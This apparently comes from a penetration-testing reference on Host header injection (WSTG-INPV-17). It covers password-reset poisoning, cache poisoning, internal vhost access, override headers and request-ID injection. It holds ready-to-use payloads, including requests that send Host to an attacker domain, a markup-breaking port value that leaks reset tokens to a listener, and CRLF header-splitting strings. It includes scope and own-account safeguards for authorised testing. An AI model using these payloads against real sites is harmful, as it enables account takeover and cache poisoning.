# Host Header Injection & Trust Abuse (WSTG-INPV-17)

Objective: manipulate the `Host` header (or the host-ish header the app trusts — `X-Forwarded-Host`, `X-Host`, `Forwarded`) to redirect app logic, poison caches, or hijack password-reset links.

```http
GET / HTTP/1.1
Host: www.attacker.com
```
Watch for a 302 to the injected domain, or content built dynamically from the header value. If direct
`Host` injection is filtered, try the override header:
```http
Host: www.example.com
X-Forwarded-Host: www.attacker.com
```

## Password reset poisoning

When a reset link is built from the request's Host value:
```php
$reset_url = "https://" . $_SERVER['HTTP_HOST'] . "/reset.php?token=" . $token;
```
```http
POST /request_password_reset.php HTTP/1.1
Host: www.attacker.com

email=user@example.org
```
The victim receives a legitimate email with an **attacker-domain** reset link carrying a *valid* token; clicking it leaks the token to the attacker, who completes the reset on the real site. Chains into `web-auth`'s Weak Password Reset section.

Where the name is validated, try a junk port (`Host: <target>:abc`). A port that lands unescaped in an HTML mail
takes markup: read the mail's raw source, close the attribute and its tag, and leave a link open
(`Host: <target>:'><a href="//<listener>/?`; swap the two quotes where the attribute uses `"`). The link swallows the
text (a new password, a token) up to the next `"` in the mail; with none after it, the link does not exist. Your
listener receives the text when the link is clicked or a scanner follows it. nginx answers `400` to a space or `/` in
`Host`, some releases to any port that is not a number: try the value in `X-Forwarded-Host` or `X-Forwarded-Port`.
Use your own account and mailbox: on another account the request can change the password, so it needs a
`state-change` gate naming that account.

## Cache poisoning via Host

An injected Host reflected into cached content (an asset URL, an absolute link) poisons that entry for every later visitor; keyed-vs-unkeyed Host handling and normalization collisions: `cache-poisoning.md`.

## Private / internal vhost access

On split-horizon DNS, an internal-only vhost (`intranet.example.org`) is often reachable externally by sending `Host: intranet.example.org` to the public-facing IP; no DNS resolution of the internal name needed.
An admin page refused as "local users only" may judge by `Host`: send `Host: localhost`, then `127.0.0.1` and the
internal names you hold, with the plain `Host` as control. The answer must be that application's admin page: a
default site also answers an unknown name.

## A frontend that routes by `Host`

**Assumption:** the frontend sends every request to its own backend, whatever `Host` says.

**Signal:** `Host: <listener>` produces a hit on your listener from the target's side, or a `502`/`504` that changes
with the value.

**Test:** `Host: <listener>` first; where the `Host` is validated, `GET https://<target>/ HTTP/1.1` with
`Host: <listener>`, or a second request on the same connection. Then internal addresses in `Host` (`192.168.0.1`
to `.254`), only ranges the scope covers and at the engagement's rate (`noise`).

**Proof:** an internal page (an admin panel, a redirect to `/admin`) that the public name never returns.

**Not it:** one default page for every value; a redirect merely built from the header.

**Siblings:** what else answers from there: `skill_ref('web-injection-ssrf', 'detection-vectors')`.

## HTTP/2 and connection-state interactions

- **`:authority` vs `Host`** — on HTTP/2 both may be present with inconsistent server priority; test
  both, and test a `Host` that contradicts `:authority` (see `http2-smuggling.md`).
- **Connection-state routing** — a frontend that routes a whole reused connection by the **first**
  request's Host lets a second request reach an internal backend the first couldn't; the
  *first-request routing* primitive in `request-smuggling.md` is a Host-trust bug at the connection
  layer.

## Override headers and request-target forms

Beyond `X-Forwarded-Host`: `X-Forwarded-Server`, `X-Host`, `X-Original-Host`, `X-HTTP-Host-Override`, `Forwarded: host=…`, and the request-target itself. Probe each in isolation (a unique marker host, e.g. `override-probe.example`) and look for the marker in redirects, absolute URLs, `Location`, emails, canonical/`<base>` tags and cache keys; a header that never appears in output is not an override.

- **Absolute-form request target**: `GET https://marker.example/ HTTP/1.1` with a different `Host:`. RFC 9112 §3.2.2 makes the target host win; proxies and apps disagree on which one routes and which one the app reads, producing routing-vs-generation differentials.
- **Method and path override headers**: `X-HTTP-Method-Override`, `X-Method-Override`, `_method` (form field), `X-Original-URL`, `X-Rewrite-URL`: they change what the *app* routes after the frontend's ACL decision. Test a harmless read (`GET` → `HEAD`) and a path swap to a public route; blocked-by-frontend-ACL routes reached through the override are an access-control finding (`skill_ref('web-config', 'infra-proxy')`).
- **Host with port/userinfo/trailing dot/duplicate headers** (`Host: a.example:80@b.example`, two `Host` lines, `Host: target.example.`): record which hop picks which. Reset-poisoning and cache-poisoning use only the value the **app** trusts, so test which header the reset-link/emailed URL builder reads, with your own account and a non-delivered or owned mailbox.

## Request and trace IDs are input

**Assumption:** `X-Request-ID`, `X-Correlation-ID`, `X-Trace-Id`, `traceparent` and their kin are metadata. Services copy them into responses, JSON log lines, upstream headers, log processors, CI jobs, SQL and shell commands.

**Signal:** a response that echoes an ID; an `-ID` name in `Access-Control-Allow-Headers` or `-Expose-Headers`; distributed tracing or an APM; code that concatenates the ID into a log or command.

**Test** (one header at a time, your own requests):
- `X-Request-ID: canary'"%&>[$`: a `500`, a changed answer or a truncated echo.
- A log line built by hand: `1"}. "payload":{"account":"456","foo":"`.
- Header split: `1%c4%8d%c4%8anew-header: f00` (CRLF where a stack keeps each character's low byte).
- A URL of your own listener as the value: leave the listener up and check it again at hand-back, since a fetch by a log consumer can come late.

**Proof:** your field or row in the API, log or error view; the extra header; the callback. Control: an ordinary ID gives none.

**Not it:** an ID the edge overwrites or validates against a strict pattern; HTML reflection alone (test it as XSS).

**Siblings:** log injection (`crlf-splitting.md`); `baggage` and other tracing headers, tested the same way; JNDI lookups and command injection where the value lands (`skill_ref('web-injection-other', 'code-ssi-jndi')`).

## Next steps

- Reset link built from the injected Host → `skill_ref('web-auth', 'reset-recovery')` for the Weak Password Reset/Change checks.
- Injected Host reflected into cacheable content → `references/cache-poisoning.md` (its buster, gate and cleanup rule applies).
- Internal vhost reachable through the public IP, or a forged host header routes per connection → `skill_ref('web-config', 'infra-proxy')` for the proxy/routing gap; the connection-state case → `references/request-smuggling.md`.
- Host header contradicted by `:authority` on an HTTP/2 frontend → `references/http2-smuggling.md`.
